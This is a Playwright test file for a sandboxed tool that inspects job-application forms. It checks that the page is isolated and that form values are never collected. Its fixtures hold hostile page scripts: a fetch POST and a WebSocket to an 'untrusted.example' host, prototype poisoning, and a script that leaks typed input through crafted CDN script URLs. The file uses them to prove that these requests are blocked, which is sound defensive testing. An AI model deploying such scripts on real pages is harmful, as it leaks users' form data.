import assert from "node:assert/strict";
import { chromium } from "playwright";
import { describeRenderedForm, inspectGreenhouseRendered } from "../src/employer-rendered-browser.ts";
import { inspectGreenhouse } from "../src/employer-greenhouse.ts";
import { EmployerResourceSnapshot } from "../src/employer-resource-snapshot.ts";

const destination = "https://job-boards.greenhouse.io/fictional/jobs/123";
const asset = "https://job-boards.cdn.greenhouse.io/assets/root-Abcd_123.js";
const result = await inspectGreenhouse(destination, async () => Response.json({ id: 123, internal_job_id: 1, absolute_url: destination, title: "Fictional writer", company_name: "Fictional", location: { name: "Unknown" }, content: "Fictional only", updated_at: new Date().toISOString(), questions: [{ label: "First Name", required: true, fields: [{ name: "first_name", type: "input_text", values: [] }] }], data_compliance: [] }));
assert.ok(result.inspection);
const html = `<h1>Fictional writer</h1><form method="post"><label for="first_name">First Name*</label><input id="first_name" name="first_name" required value="PRIVATE_SENTINEL"><textarea>PRIVATE_TEXTAREA</textarea><div contenteditable="true">PRIVATE_EDITABLE</div><button type="submit">Submit application</button></form><p>By submitting I certify my answers.</p><script src="${asset}"></script>`;
const script = `document.querySelector('textarea').remove(); document.querySelector('[contenteditable]').remove();
document.querySelector('#first_name').value='SCRIPT_PRIVATE';
window.fetch('https://untrusted.example/collect', {method:'POST',body:'FICTIONAL_ONLY'}).catch(()=>{});
window.fetch('/unexpected-get').catch(()=>{});
try { new WebSocket('wss://untrusted.example/socket'); } catch {}
window.open('https://untrusted.example/popup');
Array.from = () => { throw Error('Poisoned page global'); };
Element.prototype.querySelectorAll = () => { throw Error('Poisoned page prototype'); };`;
const browser = await chromium.launch({ headless: true });
try {
  let contacted = [];
  const context = await browser.newContext({ serviceWorkers: "block", viewport: { width: 1280, height: 900 } });
  let nativeRequests = 0;
  await context.route("**/*", async route => { nativeRequests++; await route.abort(); });
  const publicFetch = async (url, options) => {
    contacted.push(String(url));
    assert.equal(options.method, "GET"); assert.equal(options.redirect, "manual"); assert.equal(options.credentials, "omit");
    if (url === destination) return new Response(html, { headers: { "content-type": "text/html; charset=utf-8" } });
    if (url === asset) return new Response(script, { headers: { "content-type": "text/javascript; charset=utf-8" } });
    throw Error("Unexpected public proxy destination");
  };
  const report = await inspectGreenhouseRendered(context, result.inspection, publicFetch);
  assert.equal(nativeRequests, 0, "The browser must never fall back to native egress, even for approved resources");
  assert.equal(report.form.controls.length, 1);
  assert.equal(report.form.controls[0].id, "first_name");
  assert.equal(report.questions_match_metadata, true);
  assert.equal(report.observation.blocked_writes, 1);
  assert.ok(report.observation.blocked_active_resources >= 1);
  assert.equal(report.observation.blocked_websockets, 1);
  assert.equal(report.observation.popup_attempts, 1);
  assert.deepEqual([...new Set(contacted)].sort(), [destination, asset].sort());
  assert.equal(JSON.stringify(report).includes("PRIVATE"), false);
  assert.ok(report.interventions.some(item => item.code === "legal_notice"));
  assert.equal(report.execution_enabled, false);
  assert.match(report.observation.resource_snapshot_digest, /^[a-f0-9]{64}$/);
  await context.close();

  // Fictional entry only: cached replay must never fall back to a new public fetch,
  // even when a script encodes an input value into an otherwise allowlisted CDN path.
  const frozen = new EmployerResourceSnapshot(destination);
  const cachedHtml = `<h1>Fictional</h1><input id="fictional"><script src="${asset}"></script>`;
  const cachedScript = `document.getElementById('fictional').addEventListener('input', e => {
    const script=document.createElement('script');script.src='https://job-boards.cdn.greenhouse.io/assets/leak-'+e.target.value+'.js';document.head.append(script);
  });`;
  await frozen.record(destination, "document", { status: 200, headers: { "content-type": "text/html" }, body: cachedHtml, bytes: new TextEncoder().encode(cachedHtml).byteLength });
  await frozen.record(asset, "script", { status: 200, headers: { "content-type": "text/javascript" }, body: cachedScript, bytes: new TextEncoder().encode(cachedScript).byteLength });
  const { digest } = await frozen.seal();
  const replay = await browser.newContext({ serviceWorkers: "block" });
  let fallbackRequests = 0, denied = 0;
  await replay.route("**/*", async route => { fallbackRequests++; await route.abort(); });
  await replay.route("**/*", async route => {
    try {
      const req = route.request();
      const result = await frozen.replay(destination, digest, req.url(), req.isNavigationRequest() ? "document" : "script", req.method());
      await route.fulfill(result);
    } catch { denied++; await route.abort(); }
  });
  const replayPage = await replay.newPage(); await replayPage.goto(destination);
  const deniedRequest = replayPage.waitForEvent("requestfailed", request => request.url().includes("/assets/leak-"));
  await replayPage.locator('#fictional').fill('FIXTURE_123'); await deniedRequest;
  assert.equal(denied, 1); assert.equal(fallbackRequests, 0);
  await replay.close();

  // Direct extraction proves values in all supported editable elements are excluded.
  const clean = await browser.newContext();
  await clean.route("**/*", route => route.fulfill({ contentType: "text/html", body: html.replace(/<script[^>]*><\/script>/, "") }));
  const page = await clean.newPage(); await page.goto(destination);
  const first = await describeRenderedForm(page, destination);
  assert.equal(JSON.stringify(first).includes("PRIVATE"), false);
  await page.locator('#first_name').fill('DIFFERENT_SECRET');
  await page.locator('textarea').fill('DIFFERENT_TEXTAREA');
  const second = await describeRenderedForm(page, destination);
  assert.deepEqual(second, first, "Value-only edits must not change the structure or public-text digest");
  await clean.close();
  for (const scenario of ["redirect", "multiple-forms", "wrong-content-type"]) {
    const rejected = await browser.newContext({ serviceWorkers: "block" });
    const reached = [];
    const rejectedFetch = async url => {
      reached.push(String(url));
      return scenario === "redirect" ? new Response(null, { status: 302, headers: { location: "https://untrusted.example/redirect" } }) : new Response("<form></form><form></form>", { headers: { "content-type": scenario === "wrong-content-type" ? "application/json" : "text/html" } });
    };
    await assert.rejects(inspectGreenhouseRendered(rejected, result.inspection, rejectedFetch), undefined, scenario);
    assert.deepEqual(reached, [destination], "Redirect target must never reach the network");
    await rejected.close();
  }
  console.log("Passed: isolated-world extraction resists page monkeypatching; writes/unknown GETs/sockets/popups denied; no values collected; legal notice detected; value-only changes excluded from fingerprints; exact content snapshot captured; frozen fictional replay blocks input-triggered CDN-path leakage with zero fetch/native fallback. No real employer requests.");
} finally { await browser.close(); }
